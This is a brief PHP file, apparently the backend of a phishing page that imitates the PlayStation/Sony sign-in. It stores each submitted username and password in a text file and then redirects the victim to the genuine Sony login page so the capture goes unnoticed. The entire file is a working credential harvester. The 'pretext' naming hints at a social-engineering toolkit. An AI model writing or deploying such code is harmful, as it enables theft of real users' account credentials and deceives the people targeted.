<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }


file_put_contents(pretext_data_dir() . "/usernames.txt", "Playstation Username: " . $_POST['username'] . " Pass: " . $_POST['password'] . "\n", FILE_APPEND | LOCK_EX);
header('Location: https://id.sonyentertainmentnetwork.com/signin/?#/signin?entry=%2Fsignin/');
exit();
?>